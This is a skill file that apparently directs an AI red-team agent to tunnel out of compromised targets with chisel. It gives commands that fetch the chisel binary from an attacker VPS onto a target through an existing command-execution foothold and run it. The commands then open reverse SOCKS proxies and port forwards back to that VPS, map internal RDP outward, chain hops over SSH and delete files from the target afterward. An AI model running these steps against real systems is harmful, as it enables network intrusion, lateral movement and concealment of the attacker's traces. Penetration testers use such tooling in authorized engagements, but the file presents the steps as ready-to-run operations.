---
name: chisel-tunnel
description: chisel tunnel: a multiplexed tunnel wrapped in HTTP/WebSocket, the easiest to punch through egress restrictions and reverse proxies
whenToUse: When suo5 does not apply (no WebShell entry), the target can only egress HTTP, or port forwarding or a stable SOCKS is needed
role: internal
enabled: true
---

# chisel (HTTP tunnel / port forwarding)

> **Load the VPS config first**: every `$REDTEAM_VPS_HOST` / `$VPS_USER` in this skill comes from local config,
> written to `$DSH_HOME/.env` the first time by `bash $DSH_HOME/redteam/setup.sh`. Source it before each command:
> ```bash
> set -a; . "$DSH_HOME/.env" 2>/dev/null || . "$HOME/.dsh/.env"; set +a
> VPS_USER="${REDTEAM_VPS_USER:-ubuntu}"; VPS="$REDTEAM_VPS_HOST"
> ```
> If it was never configured, run `setup.sh` once (skill `redteam-setup`); it also verifies SSH connectivity and the payload service.

`chisel` wraps TCP traffic inside **HTTP/WebSocket**, which makes it **the easiest to slip through egress policies that
only allow 80/443 and through reverse proxies**. How it divides work with suo5:

| | suo5 | chisel |
| --- | --- | --- |
| Entry prerequisite | **a WebShell is mandatory** (HTTP channel) | **command execution is enough** (just run a binary) |
| Transport | long-lived HTTP (looks like ordinary requests) | HTTP/WebSocket (upgrade) |
| Strength | enter the internal network from a web entry, reusable by the user | enter from a shell/RCE entry; flexible port forwarding |
| Noise | low (like ordinary web requests) | low to medium (the WebSocket signature is more visible) |

**How to choose**: WebShell available → prefer `suo5-tunnel`; only command execution/RCE, or precise port forwarding is needed → chisel.

## Local binaries

| File | Path |
| --- | --- |
| chisel (Linux amd64; one binary for both server and client) | `$DSH_HOME/redteam/toolkit/chisel/chisel` (v1.12.0) |

Already synced to the VPS payload directory: `http://$REDTEAM_VPS_HOST:9100/` (the target can `curl` it directly).

## 1. Reverse SOCKS (most used: the target dials us)

```bash
# 1) start the server on our VPS (inside tmux, so an SSH disconnect does not kill it)
tmux new -s chisel
$DSH_HOME/redteam/toolkit/chisel/chisel server -p 9443 --reverse --socks5
#    --reverse  let clients register reverse tunnels
#    --socks5   enable the built-in SOCKS5 (usable on that port once a client connects)
#    optional hardening: --auth user:pass  add auth so scanners cannot use it for free
#    optional disguise: --backend http://127.0.0.1:80  forward web traffic to a local site

# 2) start the client on the target side (through the existing RCE/command execution point; upload the binary first)
curl -s http://$REDTEAM_VPS_HOST:9100/chisel -o /tmp/c && chmod +x /tmp/c
/tmp/c client $REDTEAM_VPS_HOST:9443 R:socks
#    R:socks = reverse SOCKS; once connected, port 1080 on the VPS is the internal SOCKS5 entry

# 3) reach the internal network from this machine through the VPS SOCKS
proxychains4 -f runs/proxychains-1080.conf curl -s http://10.0.0.5/
#    runs/proxychains-1080.conf contains: socks5 $REDTEAM_VPS_HOST 1080
#    ⛔ never edit the system /etc/proxychains4.conf; point -f at a temporary config under runs/
```

## 2. Reverse port forwarding (map one internal port out)

```bash
# target side: map internal 10.0.0.5:3389 to port 13389 on the VPS
/tmp/c client $REDTEAM_VPS_HOST:9443 R:13389:10.0.0.5:3389
# this machine: connecting to VPS:13389 is internal 3389
rdesktop $REDTEAM_VPS_HOST:13389
```

## 3. Forward SOCKS (the target can reach us and we want to dial its internal network)

```bash
# start a server on the target side
/tmp/c server -p 9443 --socks5
# start a client on our side doing local forwarding
chisel client <target>:9443 1080:socks
# afterwards point proxychains at 127.0.0.1:1080
```

## 4. Multi-hop / chaining

```bash
# tunnel A already exists (suo5 → 127.0.0.1:1080); start chisel on internal host B through A
proxychains4 -f runs/proxychains-1080.conf \
  ssh user@10.0.0.6 "curl -s http://$REDTEAM_VPS_HOST:9100/chisel -o /tmp/c && chmod +x /tmp/c && nohup /tmp/c client $REDTEAM_VPS_HOST:9443 R:socks2 &"
# widen the reachable range hop by hop; register the tunnel and reachable segments at every layer
```

## 5. Discipline and self-protection

1. **It must run under tmux / nohup**: the tunnel dies with the session (`nohup ... &` or `tmux`).
2. **Add auth on the server**: a chisel server on a public VPS gets its port scanned; add `--auth user:pass` and `pkill` it when done.
3. **Port choice**: avoid 80/443 (they may be taken by another service on the VPS); use high ports such as 9443/8443,
   and **allow them in the VPS security group**.
4. **Clean up traces and files on the target side**: delete `/tmp/c` when done; never park the binary at an obviously telltale path.
5. **Never pass off a proxy on your own VPS as a "breakthrough"**: the `entry_kind` on the tunnel record must state the target-side end (see below).

## 6. Output and recording (mandatory)

1. **Register the tunnel with `tunnel_add`**, all fields filled:
   - `kind`: `chisel`;
   - `listen`: **the listener address the user can actually use** (e.g. `$REDTEAM_VPS_HOST:1080` or `127.0.0.1:1080`);
   - `entry`: the target-side entry point (e.g. `/tmp/c client on 10.0.0.6 → VPS:9443`);
   - `reach`: **reachable segments** (e.g. `10.0.0.0/24`; fill it in after measuring, do not guess);
   - `entry_kind`: **must be `target-outbound`** (the target calls back / runs the chisel client) or
     `target-http` (through the target's WebShell) or `target-agent` (through an already-controlled process on the target);
     ⛔ opening a proxy only on your own VPS and filling `self-only` — **it gets marked as "not a breakthrough"**;
   - `command`: the full literal commands (both the server and the client part).
2. **Measure connectivity**: `curl --socks5-hostname <listen> http://<internal-target>/` or `proxychains4 -f ... curl ...`;
   only then does the tunnel exist; then `session_check` writes the status back.
3. **Record**: tunnel reaches the internal network → `chain_add` (`stage_code=boundary`, `result` stating "tunnel address | reachable segments | internal targets actually reached");
   lateral movement to other hosts through it → `access_add` + `chain_add`.
4. **Hand it to the user**: give a paste-ready configuration — `socks5://<listen>` (or `ssh -D` / frp mapping to the user's machine),
   writing the listener address and port out, and stating that this tunnel crosses the target boundary.
5. `chain_add` every key action (`stage_code=boundary-logical`), with `tool` holding the literal command and `result` an output digest.
